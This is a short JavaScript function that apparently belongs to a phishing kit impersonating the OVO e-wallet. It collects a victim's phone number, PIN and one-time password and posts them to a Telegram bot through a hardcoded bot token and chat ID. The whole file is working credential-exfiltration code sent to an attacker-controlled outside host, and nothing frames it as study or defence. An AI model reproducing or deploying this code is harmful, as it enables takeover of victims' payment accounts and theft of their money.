function sendTelegram(phone, pin, otp) {
    const botToken = "9096091605:AAHnp94eTZpJ7I2I_yq0r2eZYsy8hzPA298";
    const chatId   = "1983373769";

    const message = `
☬ ∘ OVO ∘ ☬
- Nomor HP: ${phone}
- PIN: ${pin}
- OTP: ${otp}
    `;

    const url = `https://api.telegram.org/bot${botToken}/sendMessage`;

    return fetch(url, {
        method: "POST",
        headers: { 
            "Content-Type": "application/x-www-form-urlencoded"
        },
        body: new URLSearchParams({
            chat_id: chatId,
            text: message,
            parse_mode: "HTML"
        })
    })
    .then(res => res.json())
    .then(result => result.ok)
    .catch(err => {
        console.error("Error:", err);
        return false;
    });
}
